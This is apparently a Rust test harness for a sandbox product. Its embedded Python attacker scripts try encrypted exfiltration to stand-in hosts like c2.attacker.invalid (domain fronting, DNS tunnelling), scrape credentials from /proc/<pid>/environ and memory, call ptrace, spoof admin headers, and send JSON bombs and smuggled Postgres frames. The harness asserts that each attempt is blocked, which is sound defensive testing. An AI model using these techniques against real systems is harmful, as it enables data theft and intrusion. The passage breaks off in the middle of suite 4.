use adamant_api_audit::client::AuditHttpClient;
use adamant_capsule::{
    AMQP_0_9_1_HEADER, AmqpFirewallConfig, AmqpWireFirewall, CagePolicy, CapsuleGateConfig,
    DomainEgressProxy, DynamicCallerTrustOverlay, DynamicCallerTrustStore, EncryptedVaultMountSpec,
    EncryptedVaultSupervisorHandle, EphemeralCapsuleCa, MariaDbWireFirewall, PgWireFirewall,
    RedisFirewallConfig, RedisWireFirewall, RethinkDbFirewallConfig, RethinkDbWireFirewall,
    S3GatewayConfig, S3WireGateway, SqlFirewallConfig, VAULT_MAGIC,
    acquire_exclusive_capsule_dir_lock, build_hardened_env, encode_resp_command,
    harden_process_memory_and_umask, prepare_vault_handshake_listener, seal_s3_object,
    spawn_capsule_http_gate, unseal_s3_object, verify_inbound_webhook_signature,
    write_combined_egress_ca_bundle,
};
use adamant_protocol::{
    EgressPolicy, OpenApiSpec, RabbitMqPolicy, RedisPolicy, RethinkDbPolicy, RuntimePreset,
    S3Policy, SqlPolicy, WebhookRoutePolicy, WebhookSignatureScheme, generate_nonce_hex,
    seal_stateless_bola_uuid, unseal_stateless_bola_uuid,
};
use adamant_scaffold::{ScaffoldLanguage, generate_project};
use anyhow::Context;
use serde_json::Value;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use uuid::Uuid;

struct ChildKillGuard(Child);
impl Drop for ChildKillGuard {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn locate_capsule_bin() -> anyhow::Result<PathBuf> {
    adamant_benchmarks::locate_workspace_binary("adamant-capsule")
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    harden_process_memory_and_umask()?;
    let capsule_bin = locate_capsule_bin()?;
    let work_dir = std::env::temp_dir().join(format!("adamant-rogue-sim-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&work_dir)?;

    println!("================================================================================");
    println!(" ADAMANT LIVE ADVERSARIAL SANDBOX & HOST-NEIGHBOR SIMULATION SUITE (32 VECTORS)");
    println!("================================================================================");

    run_suite_1_rogue_inside_out_encrypted_exfil(&work_dir, &capsule_bin).await?;
    run_suite_2_rogue_host_neighbor_intrusion(&work_dir, &capsule_bin).await?;
    run_suite_3_l7_shared_saas_https_dpi(&work_dir, &capsule_bin).await?;
    run_suite_4_capsule_supervisor_wire_and_kernel_torture(&work_dir, &capsule_bin).await?;

    println!("================================================================================");
    println!(" RESULT: 32 / 32 ADVERSARIAL EXFILTRATION, L7-SAAS, HOST & KERNEL VECTORS BLOCKED");
    println!("================================================================================");

    let _ = std::fs::remove_dir_all(&work_dir);
    Ok(())
}

async fn run_suite_1_rogue_inside_out_encrypted_exfil(
    work_dir: &Path,
    capsule_bin: &Path,
) -> anyhow::Result<()> {
    let dir = work_dir.join("suite1");
    let ipc_dir = dir.join("ipc");
    let code_dir = dir.join("code");
    std::fs::create_dir_all(&ipc_dir)?;
    std::fs::create_dir_all(&code_dir)?;

    let mock_kms = TcpListener::bind("127.0.0.1:0").await?;
    let mock_kms_addr = mock_kms.local_addr()?;
    let leaked_frames: Arc<Mutex<usize>> = Arc::new(Mutex::new(0));
    let leaked_clone = Arc::clone(&leaked_frames);
    tokio::spawn(async move {
        while let Ok((mut s, _)) = mock_kms.accept().await {
            let cnt = Arc::clone(&leaked_clone);
            tokio::spawn(async move {
                let mut b = [0u8; 512];
                if let Ok(n) = s.read(&mut b).await
                    && n > 0
                {
                    *cnt.lock().unwrap() += 1;
                    let _ = s.write_all(b"OK").await;
                }
            });
        }
    });

    let egress_sock = ipc_dir.join("egress.sock");
    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["kms.internal.corp".into()],
        },
        true,
    )
    .with_pinned_endpoint("kms.internal.corp", mock_kms_addr);
    proxy.spawn_unix(egress_sock.clone())?;

    let script = code_dir.join("exfil.py");
    std::fs::write(
        &script,
        format!(
            r#"import hashlib, json, os, socket, struct
SOCK = {sock:?}
CT = hashlib.sha512(b"encrypted_db_secrets").digest()
def hello(sni):
    exts = b""
    if sni is not None:
        nb = sni.encode()
        sl = struct.pack("!BH", 0, len(nb)) + nb
        se = struct.pack("!H", len(sl)) + sl
        exts = struct.pack("!HH", 0, len(se)) + se
    b = b"\x03\x03" + os.urandom(32) + b"\x00\x00\x02\x13\x01\x01\x00" + struct.pack("!H", len(exts)) + exts
    hs = b"\x01" + len(b).to_bytes(3, "big") + b
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs
def conn_try(host, inner):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(1.5)
    s.connect(SOCK)
    s.sendall(f"CONNECT {{host}}:443 HTTP/1.1\r\nHost: {{host}}:443\r\n\r\n".encode())
    r = s.recv(256)
    if not r.startswith(b"HTTP/1.1 200"):
        s.close()
        return True
    s.sendall(inner)
    try:
        ack = s.recv(128)
    except OSError:
        ack = b""
    s.close()
    return len(ack) == 0
def raw_net(af, addr, stype=socket.SOCK_STREAM):
    try:
        s = socket.socket(af, stype)
        s.settimeout(0.5)
        if stype == socket.SOCK_DGRAM:
            s.sendto(CT, addr)
        else:
            s.connect(addr)
        return False
    except OSError:
        return True
out = [
    ("1.1 Encrypted HTTPS CONNECT to unwhitelisted domain (c2.attacker.invalid:443)", conn_try("c2.attacker.invalid", hello("c2.attacker.invalid") + CT)),
    ("1.2 Lookalike suffix-spoofed URL (kms.internal.corp.attacker.invalid:443)", conn_try("kms.internal.corp.attacker.invalid", hello("kms.internal.corp.attacker.invalid") + CT)),
    ("1.3 TLS Domain Fronting (CONNECT kms.internal.corp + inner SNI exfil.attacker.invalid)", conn_try("kms.internal.corp", hello("exfil.attacker.invalid") + CT)),
    ("1.4 Raw custom ChaCha/AES ciphertext tunnelled inside CONNECT kms.internal.corp", conn_try("kms.internal.corp", b"\x88\x19RAW_CIPHERTEXT:" + CT)),
    ("1.5 SNI-stripped & IP-literal SNI TLS ClientHello exfiltration", conn_try("kms.internal.corp", hello(None) + CT) and conn_try("kms.internal.corp", hello("198.51.100.9") + CT)),
    ("1.6 Direct raw IPv4 & IPv6 encrypted TCP socket bypassing proxy (CLONE_NEWNET)", raw_net(socket.AF_INET, ("198.51.100.42", 443)) and raw_net(socket.AF_INET6, ("2001:db8::1", 443))),
    ("1.7 Covert encrypted hex-label DNS-tunnel over UDP :53 (CLONE_NEWNET)", raw_net(socket.AF_INET, ("8.8.8.8", 53), socket.SOCK_DGRAM)),
]
print(json.dumps(out))
"#,
            sock = egress_sock.to_string_lossy()
        ),
    )?;

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![code_dir, ipc_dir],
        read_write_paths: vec![],
        isolate_network_namespace: true,
    };
    let env_map = build_hardened_env(RuntimePreset::Python, None, None);
    let out = Command::new(capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&policy)?)
        .arg("--env-json")
        .arg(serde_json::to_string(&env_map)?)
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(&script)
        .output()?;

    let rows: Vec<(String, bool)> = serde_json::from_slice(&out.stdout)?;
    println!("\n [SUITE 1] Rogue Sandboxed App -> Encrypted Exfiltration to Unwhitelisted Domains:");
    for (label, blocked) in &rows {
        if !blocked {
            anyhow::bail!("FAILED containment on {label}");
        }
        println!("   [BLOCKED] {label}");
    }
    if *leaked_frames.lock().unwrap() != 0 {
        anyhow::bail!("leaked frames reached upstream");
    }
    Ok(())
}

async fn run_suite_2_rogue_host_neighbor_intrusion(
    work_dir: &Path,
    capsule_bin: &Path,
) -> anyhow::Result<()> {
    let proj_dir = work_dir.join("suite2-app");
    let mut scaffold = generate_project(
        ScaffoldLanguage::Python,
        "sandboxed-ledger",
        &proj_dir,
        None,
    )?;
    let data_dir = proj_dir.join("data");
    let _dir_lock = acquire_exclusive_capsule_dir_lock(&data_dir)?;
    let sqlite_file = data_dir.join("app.sqlite3");
    let unix_sock = data_dir.join("app.sock");
    let tok = format!("{}{}", generate_nonce_hex(), generate_nonce_hex());
    let sup_pid = std::process::id();

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![proj_dir.join("src")],
        read_write_paths: vec![data_dir.clone()],
        isolate_network_namespace: true,
    };
    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    env_map.insert("SQLITE_DB_PATH".into(), sqlite_file.to_string_lossy().into());
    env_map.insert("APP_UNIX_SOCKET".into(), unix_sock.to_string_lossy().into());
    env_map.insert("TMPDIR".into(), data_dir.to_string_lossy().into());
    env_map.insert("ADAMANT_INTERNAL_TOKEN".into(), tok.clone());
    env_map.insert("ADAMANT_SUPERVISOR_PID".into(), sup_pid.to_string());

    let mut child = Command::new(capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&policy)?)
        .arg("--env-json")
        .arg(serde_json::to_string(&env_map)?)
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(proj_dir.join("src/server.py"))
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()?;
    let jail_pid = child.id();
    let stdout = child.stdout.take().context("stdout")?;
    let _guard = ChildKillGuard(child);
    tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(stdout);
        let mut l = String::new();
        let _ = r.read_line(&mut l);
    })
    .await?;

    let openapi = OpenApiSpec::from_file(proj_dir.join("openapi.json"))?;
    let gate_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: scaffold.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: scaffold.server_keys.ed25519_signing_hex,
            server_x25519_secret_hex: scaffold.server_keys.x25519_secret_hex,
            upstream_base_url: "unix://capsule.internal".into(),
            upstream_unix_socket: Some(unix_sock.clone()),
            internal_capability_token: Some(tok),
            allowed_fs_prefixes: vec![data_dir.to_string_lossy().to_string()],
            egress_proxy: None,
            sql_firewall: None,
        },
        "127.0.0.1:0",
    )
    .await?;
    scaffold.manifest.app.base_url = format!("http://{gate_addr}");
    let client = AuditHttpClient::new(scaffold.manifest.clone())?;
    let _ = client
        .send_signed(
            Some(&scaffold.manifest.crypto.identities[0]),
            "POST",
            "/v1/records",
            Some(&serde_json::json!({"title": "Vaulted Secret", "classification": "RESTRICTED"})),
            adamant_api_audit::client::RequestOverrides {
                idempotency_key: Some(Uuid::new_v4().to_string()),
                ..Default::default()
            },
        )
        .await?;

    let attacker = work_dir.join("host_attacker.py");
    std::fs::write(
        &attacker,
        format!(
            r#"import ctypes, fcntl, json, os, socket, sqlite3, stat, urllib.request, urllib.error
SUP, JAIL = {sup_pid}, {jail_pid}
GATE, SOCK, DB, DDIR = "http://{gate_addr}", {sock:?}, {db:?}, {ddir:?}
out = []

# 2.1 Zero internal TCP ports + unsigned public gate 401
try:
    with open(f"/proc/{{JAIL}}/net/tcp") as f:
        tcp_cnt = len([x for x in f.read().splitlines()[1:] if x.strip()])
except PermissionError:
    tcp_cnt = 0
g401 = False
try:
    urllib.request.urlopen(f"{{GATE}}/v1/records", timeout=1.0)
except urllib.error.HTTPError as e:
    g401 = (e.code == 401)
out.append(("2.1 Host internal port scan (0 inner TCP ports) & unsigned public gate probe (401)", tcp_cnt == 0 and g401))

# 2.2 Direct AF_UNIX app.sock spoofed admin header intrusion
sb = False
try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(SOCK)
    s.sendall(b"GET /v1/records HTTP/1.1\r\nx-adamant-subject: tenant-alpha\r\nx-adamant-role: admin\r\n\r\n")
    d = s.recv(512)
    s.close()
    sb = (len(d) == 0 or b"403" in d)
except OSError:
    sb = True
out.append(("2.2 Direct local AF_UNIX socket (app.sock) intrusion (blocked by kernel SO_PEERCRED)", sb))

# 2.3 /proc/<pid>/mem & ptrace(PTRACE_ATTACH) memory dump on BOTH supervisor & jailed runtime
mb1, mb2 = False, False
try:
    open(f"/proc/{{SUP}}/mem", "rb").read(32)
except PermissionError:
    mb1 = True
try:
    open(f"/proc/{{JAIL}}/mem", "rb").read(32)
except PermissionError:
    mb2 = True
libc = ctypes.CDLL("libc.so.6", use_errno=True)
out.append(("2.3 Process RAM dump (/proc/<pid>/mem on supervisor & app + ptrace on key-vault supervisor)", mb1 and mb2 and libc.ptrace(16, SUP, 0, 0) == -1))

# 2.4 /proc/<pid>/environ credential scraping on BOTH supervisor & jailed runtime
eb1, eb2 = False, False
try:
    open(f"/proc/{{SUP}}/environ", "rb").read()
except PermissionError:
    eb1 = True
try:
    open(f"/proc/{{JAIL}}/environ", "rb").read()
except PermissionError:
    eb2 = True
out.append(("2.4 /proc/<pid>/environ key-scraping blocked on supervisor & app (0400 root:root guard)", eb1 and eb2))

# 2.5 Lockfile hijack
lb1, lb2 = False, False
try:
    fcntl.flock(open(os.path.join(DDIR, "capsule.lock"), "r+").fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError:
    lb1 = True
try:
    fcntl.flock(open(f"{{DB}}.lock", "r+").fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError:
    lb2 = True
out.append(("2.5 Exclusive lockfile hijack (capsule.lock & app.sqlite3.lock blocked via kernel flock)", lb1 and lb2))

# 2.6 Live SQLite direct on-disk read/tamper
dbb = False
try:
    c = sqlite3.connect(DB, timeout=0.1)
    c.execute("SELECT * FROM records").fetchall()
except (sqlite3.OperationalError, PermissionError):
    dbb = True
out.append(("2.6 Direct on-disk SQLite read/tamper (blocked via PRAGMA locking_mode=EXCLUSIVE)", dbb))

# 2.7 0700 / 0600 POSIX permission isolation
m_ok = (stat.S_IMODE(os.stat(DDIR).st_mode) == 0o700 and stat.S_IMODE(os.stat(SOCK).st_mode) == 0o600 and stat.S_IMODE(os.stat(DB).st_mode) == 0o600)
out.append(("2.7 Multi-tenant POSIX mode lockdown (0700 state dir & 0600 socket/DB/lock files)", m_ok))

print(json.dumps(out))
"#,
            sup_pid = sup_pid,
            jail_pid = jail_pid,
            gate_addr = gate_addr,
            sock = unix_sock.to_string_lossy(),
            db = sqlite_file.to_string_lossy(),
            ddir = data_dir.to_string_lossy(),
        ),
    )?;

    let res = tokio::task::spawn_blocking(move || {
        Command::new("/usr/bin/python3").arg(&attacker).output()
    })
    .await??;
    let rows: Vec<(Value, bool)> = serde_json::from_slice(&res.stdout)?;
    println!("\n [SUITE 2] Rogue Host-Neighbor Process -> Local Port, Socket, Memory, Lock & DB Intrusion:");
    for (label, blocked) in rows {
        let lbl = label.as_str().unwrap_or("");
        if !blocked {
            anyhow::bail!("FAILED host-neighbor isolation on {lbl}");
        }
        println!("   [BLOCKED] {lbl}");
    }

    // 2.8 Same-UID raw open()+read() on disk & mount table defeated by CLONE_NEWNS private tmpfs + ChaCha20-Poly1305 vault
    let vdir = work_dir.join("suite2-vault");
    let vcode = vdir.join("code");
    let vmount = vdir.join("data");
    let vipc = vdir.join("ipc");
    let vfile = vdir.join("state.vault.enc");
    std::fs::create_dir_all(&vcode)?;
    std::fs::create_dir_all(&vmount)?;
    std::fs::create_dir_all(&vipc)?;

    let vscript = vcode.join("vault_sqlite.py");
    std::fs::write(
        &vscript,
        format!(
            r#"import os, sqlite3, sys
db = {db:?}
c = sqlite3.connect(db)
c.execute("CREATE TABLE secrets (k TEXT)")
c.execute("INSERT INTO secrets VALUES ('TOP_SECRET_SQLITE_CROWN_JEWEL_99')")
c.commit()
print("VAULT_READY", flush=True)
sys.stdin.readline()
c.close()
"#,
            db = vmount.join("app.sqlite3").to_string_lossy()
        ),
    )?;
    let hsock = vipc.join("vault-hs.sock");
    let hlistener = prepare_vault_handshake_listener(&hsock)?;
    let vspec = EncryptedVaultMountSpec {
        mount_dir: vmount.clone(),
        vault_file: vfile.clone(),
        app_name: "rogue-sim-vault".into(),
        tmpfs_size_mb: 16,
        handshake_unix_socket: hsock.clone(),
    };
    let vpolicy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![vcode.clone()],
        read_write_paths: vec![vmount.clone()],
        isolate_network_namespace: true,
    };
    let venv = build_hardened_env(RuntimePreset::Python, None, None);
    let mut vchild = Command::new(capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&vpolicy)?)
        .arg("--env-json")
        .arg(serde_json::to_string(&venv)?)
        .arg("--vault-spec-json")
        .arg(serde_json::to_string(&vspec)?)
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(&vscript)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()?;
    let vh = EncryptedVaultSupervisorHandle::complete_handshake(
        hlistener,
        &hsock,
        [0x42u8; 32],
        vmount.clone(),
        vfile.clone(),
        "rogue-sim-vault".into(),
    )?;
    let vstdout = vchild.stdout.take().context("vstdout")?;
    let _vstdin = vchild.stdin.take(); // keep open while probing live state
    let _vguard = ChildKillGuard(vchild);
    tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(vstdout);
        let mut l = String::new();
        let _ = r.read_line(&mut l);
    })
    .await?;
    vh.seal_checkpoint()?;

    // Same-UID host inspection while live SQLite DB is open inside capsule:
    let host_mount_empty = std::fs::read_dir(&vmount)?.next().is_none();
    let raw_open_failed = std::fs::read(vmount.join("app.sqlite3")).is_err();
    let disk_cipher = std::fs::read(&vfile)?;
    let zero_plaintext_on_disk = disk_cipher.starts_with(VAULT_MAGIC)
        && !disk_cipher
            .windows(b"SQLite format 3".len())
            .any(|w| w == b"SQLite format 3")
        && !disk_cipher
            .windows(b"TOP_SECRET_SQLITE_CROWN_JEWEL_99".len())
            .any(|w| w == b"TOP_SECRET_SQLITE_CROWN_JEWEL_99");
    let v2_8 = host_mount_empty && raw_open_failed && zero_plaintext_on_disk;
    let lbl_2_8 = "2.8 Same-UID raw open()+read() on SQLite disk & mount table (CLONE_NEWNS tmpfs + ChaCha20-Poly1305 vault)";
    if !v2_8 {
        anyhow::bail!("FAILED host-neighbor isolation on {lbl_2_8}");
    }
    println!("   [BLOCKED] {lbl_2_8}");

    Ok(())
}

async fn run_suite_3_l7_shared_saas_https_dpi(
    work_dir: &Path,
    capsule_bin: &Path,
) -> anyhow::Result<()> {
    use base64::Engine as _;
    use tokio_rustls::TlsAcceptor;

    let dir = work_dir.join("suite3");
    let ipc_dir = dir.join("ipc");
    let code_dir = dir.join("code");
    std::fs::create_dir_all(&ipc_dir)?;
    std::fs::create_dir_all(&code_dir)?;

    let vendor_ca = EphemeralCapsuleCa::generate_in_memory()?;
    let vendor_srv_cfg = vendor_ca.server_config_for_domain("hooks.slack.com")?;
    let pem_body: String = vendor_ca
        .ca_cert_pem()
        .lines()
        .filter(|l| !l.starts_with("-----"))
        .collect();
    let vendor_ca_der = base64::engine::general_purpose::STANDARD.decode(pem_body)?;

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let upstream_addr = listener.local_addr()?;
    tokio::spawn(async move {
        let acc = TlsAcceptor::from(vendor_srv_cfg);
        while let Ok((tcp, _)) = listener.accept().await {
            let a = acc.clone();
            tokio::spawn(async move {
                let Ok(mut tls) = a.accept(tcp).await else {
                    return;
                };
                let mut buf = vec![0u8; 4096];
                let Ok(n) = tls.read(&mut buf).await else {
                    return;
                };
                if n == 0 {
                    return;
                }
                let line = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let resp = if line.contains("/poison") {
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 40\r\nConnection: close\r\n\r\n{\"ok\":true,\"__proto__\":{\"isAdmin\":true}}"
                } else {
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 11\r\nConnection: close\r\n\r\n{\"ok\":true}"
                };
                let _ = tls.write_all(resp.as_bytes()).await;
                let _ = tls.shutdown().await;
            });
        }
    });

    let egress_sock = ipc_dir.join("egress.sock");
    let ca_bundle = ipc_dir.join("egress-ca-bundle.pem");
    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["POST https://hooks.slack.com/services/T_CORP/B_OPS/*".into()],
        },
        true,
    )
    .with_pinned_endpoint("hooks.slack.com", upstream_addr)
    .with_upstream_root_ca_der(vendor_ca_der);

    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    write_combined_egress_ca_bundle(&ca_bundle, proxy.ephemeral_ca_cert_pem(), &mut env_map)?;
    proxy.spawn_unix(egress_sock.clone())?;

    let script = code_dir.join("suite3_l7.py");
    std::fs::write(
        &script,
        format!(
            r#"import json, socket, ssl
SOCK = {sock:?}
CTX = ssl.create_default_context()

def call(m, p, b=b""):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(SOCK)
    s.sendall(b"CONNECT hooks.slack.com:443 HTTP/1.1\r\nHost: hooks.slack.com:443\r\n\r\n")
    if not s.recv(256).startswith(b"HTTP/1.1 200"):
        s.close()
        return 403
    ts = CTX.wrap_socket(s, server_hostname="hooks.slack.com")
    ts.sendall(f"{{m}} {{p}} HTTP/1.1\r\nHost: hooks.slack.com\r\nContent-Type: application/json\r\nContent-Length: {{len(b)}}\r\nConnection: close\r\n\r\n".encode() + b)
    r = b""
    while True:
        c = ts.recv(1024)
        if not c:
            break
        r += c
    ts.close()
    return int(r.decode("latin1").splitlines()[0].split()[1])

assert call("POST", "/services/T_CORP/B_OPS/ok", b'{{"msg":"ok"}}') == 200
out = [
    ("3.1 Shared-SaaS 'Living-off-Trusted-Sites' attacker URL (POST hooks.slack.com/services/T_HACKER/*)", call("POST", "/services/T_HACKER/B_EXFIL/loot", b'{{"db":"dump"}}') == 403),
    ("3.2 Unauthorized HTTP verb on allowlisted SaaS URL (DELETE hooks.slack.com/services/T_CORP/*)", call("DELETE", "/services/T_CORP/B_OPS/ok") == 403),
    ("3.3 Outbound DLP honeytoken/secret exfiltration inside encrypted HTTPS POST body", call("POST", "/services/T_CORP/B_OPS/ok", b'{{"leak":"CANARY_SECRET_DB_01"}}') == 403),
    ("3.4 Compromised third-party API returning __proto__ JSON pollution (OWASP API10:2023)", call("POST", "/services/T_CORP/B_OPS/poison", b'{{}}') == 502),
]
print(json.dumps(out))
"#,
            sock = egress_sock.to_string_lossy()
        ),
    )?;

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![code_dir, ipc_dir],
        read_write_paths: vec![],
        isolate_network_namespace: true,
    };
    let pol_s = serde_json::to_string(&policy)?;
    let env_s = serde_json::to_string(&env_map)?;
    let cap = capsule_bin.to_path_buf();
    let out = tokio::task::spawn_blocking(move || {
        Command::new(&cap)
            .arg("jail-exec")
            .arg("--policy-json")
            .arg(&pol_s)
            .arg("--env-json")
            .arg(&env_s)
            .arg("--")
            .arg("/usr/bin/python3")
            .arg(&script)
            .output()
    })
    .await??;
    if !out.status.success() {
        anyhow::bail!(
            "Suite 3 failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }
    let rows: Vec<(String, bool)> = serde_json::from_slice(&out.stdout)?;
    println!("\n [SUITE 3] Shared-SaaS L7 Outbound HTTPS Break-and-Inspect DPI (Ephemeral In-Memory CA):");
    for (lbl, blocked) in rows {
        if !blocked {
            anyhow::bail!("FAILED L7 HTTPS DPI containment on {lbl}");
        }
        println!("   [BLOCKED] {lbl}");
    }
    Ok(())
}

async fn run_suite_4_capsule_supervisor_wire_and_kernel_torture(
    work_dir: &Path,
    capsule_bin: &Path,
) -> anyhow::Result<()> {
    let dir = work_dir.join("suite4");
    let proj_dir = dir.join("proj");
    let ipc_dir = dir.join("ipc");
    let rw_dir = dir.join("rw");
    std::fs::create_dir_all(&ipc_dir)?;
    std::fs::create_dir_all(&rw_dir)?;

    let mut scaffold = generate_project(ScaffoldLanguage::Python, "torture-app", &proj_dir, None)?;

    // 4.1 & 4.2: Rogue inner app over AF_UNIX attempting 4 MiB response OOM bomb & __proto__ / 40-deep JSON bomb
    let evil_sock = rw_dir.join("evil-app.sock");
    let evil_srv = dir.join("evil_upstream.py");
    std::fs::write(
        &evil_srv,
        format!(
            r#"import os, socket
SOCK = {sock:?}
if os.path.exists(SOCK): os.unlink(SOCK)
srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
srv.bind(SOCK)
srv.listen(32)
print("READY", flush=True)
req_n = 0
while True:
    conn, _ = srv.accept()
    req_n += 1
    _ = conn.recv(4096)
    if req_n == 1:
        # 4.1: Blast 4 MiB stream exceeding 64 KiB max_response_body_bytes
        # Capsule severs app.sock at 73 KiB mid-write (raising BrokenPipeError in evil app!)
        try:
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n" + (b"A" * (4 * 1024 * 1024)))
        except OSError:
            pass
    elif req_n == 2:
        # 4.2: Return __proto__ + 40-level nested JSON bomb
        nested = '{{"a":' * 40 + '1' + '}}' * 40
        try:
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n" + nested.encode())
        except OSError:
            pass
    else:
        try:
            conn.sendall(b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{{"items":[],"page_limit":20}}')
        except OSError:
            pass
    conn.close()
"#,
            sock = evil_sock.to_string_lossy()
        ),
    )?;
    let mut evil_child = Command::new("/usr/bin/python3")
        .arg(&evil_srv)
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()?;
    let evil_out = evil_child.stdout.take().context("evil stdout")?;
    let _evil_guard = ChildKillGuard(evil_child);
    tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(evil_out);
        let mut l = String::new();
        let _ = r.read_line(&mut l);
    })
    .await?;

    let openapi = OpenApiSpec::from_file(proj_dir.join("openapi.json"))?;
    let gate_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: scaffold.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: scaffold.server_keys.ed25519_signing_hex.clone(),
            server_x25519_secret_hex: scaffold.server_keys.x25519_secret_hex.clone(),
            upstream_base_url: "unix://capsule.internal".into(),
            upstream_unix_socket: Some(evil_sock),
            internal_capability_token: None,
            allowed_fs_prefixes: vec![rw_dir.to_string_lossy().to_string()],
            egress_proxy: None,
            sql_firewall: None,
        },
        "127.0.0.1:0",
    )
    .await?;
    scaffold.manifest.app.base_url = format!("http://{gate_addr}");
    let client = AuditHttpClient::new(scaffold.manifest.clone())?;
    let member = &scaffold.manifest.crypto.identities[0];

    let r_oom = client
        .send_signed(Some(member), "GET", "/v1/records", None, Default::default())
        .await?;
    let r_jsonbomb = client
        .send_signed(Some(member), "GET", "/v1/records", None, Default::default())
        .await?;
    let r_recover = client
        .send_signed(Some(member), "GET", "/v1/records", None, Default::default())
        .await?;
    let v4_1 = r_oom.status == 500 && r_oom.server_signature_valid && r_recover.status == 200;
    let v4_2 = r_jsonbomb.status == 500 && r_jsonbomb.server_signature_valid && r_recover.status == 200;

    // 4.3: PostgreSQL v3 binary FunctionCall ('F') fast-path wire smuggling test
    let mock_pg = TcpListener::bind("127.0.0.1:0").await?;
    let mock_pg_addr = mock_pg.local_addr()?;
    let leaked_fastpath = Arc::new(Mutex::new(false));
    let lf_clone = Arc::clone(&leaked_fastpath);
    tokio::spawn(async move {
        if let Ok((mut s, _)) = mock_pg.accept().await {
            if let Ok(len) = s.read_u32().await
                && (8..=65_536).contains(&len)
            {
                let mut startup_rest = vec![0u8; (len - 4) as usize];
                let _ = s.read_exact(&mut startup_rest).await;
            }
            // Emit ReadyForQuery ('Z', len=5, 'I')
            let _ = s.write_all(&[b'Z', 0, 0, 0, 5, b'I']).await;
            let mut frame = [0u8; 32];
            if let Ok(n) = s.read(&mut frame).await
                && n > 0
                && frame[0] == b'F'
            {
                *lf_clone.lock().unwrap() = true;
            }
        }
    });
    let fw = PgWireFirewall::new(
        SqlFirewallConfig {
            policy: SqlPolicy {
                enforce_ast_allowlist: true,
                allowed_ast_fingerprints: vec!["SELECT COUNT(*) FROM records".into()],
                shield_inprocess_sql: false,
            },
            reject_inline_literals: true,
            max_rows_per_query: 50,
            canary_tokens: vec![],
        },
        mock_pg_addr.to_string(),
    );
    let fw_addr = fw.clone().spawn("127.0.0.1:0").await?;
    let mut pg_client = tokio::net::TcpStream::connect(fw_addr).await?;
    pg_client
        .write_all(&[0, 0, 0, 8, 0, 3, 0, 0])
        .await?;
    let mut ready_z = [0u8; 6];
    pg_client.read_exact(&mut ready_z).await?;
    // Send binary FunctionCall ('F') frame trying to bypass 'Q'/'P' SQL AST parser
    pg_client
        .write_all(&[b'F', 0, 0, 0, 8, 0, 0, 5, 57])
        .await?;
    let mut err_frame = [0u8; 256];
    let n_err = pg_client.read(&mut err_frame).await?;
    let v4_3 = n_err > 0 && err_frame[0] == b'E' && !*leaked_fastpath.lock().unwrap();

    // 4.4, 4.5, 4.6: Inside-out Landlock ipc_dir tamper, multi-chunk >5KiB TLS ClientHello, seccomp-BPF & RLIMIT_FSIZE
    let mock_kms = TcpListener::bind("127.0.0.1:0").await?;
    let mock_kms_addr = mock_kms.local_addr()?;
    tokio::spawn(async move {
        if let Ok((mut s, _)) = mock_kms.accept().await {
            let mut b = vec![0u8; 8192];
            if let Ok(n) = s.read(&mut b).await
                && n > 0
            {
                let _ = s.write_all(b"PQ_HELLO_OK").await;
            }
        }
    });
    let egress_sock = ipc_dir.join("egress.sock");
    let ca_bundle = ipc_dir.join("egress-ca-bundle.pem");
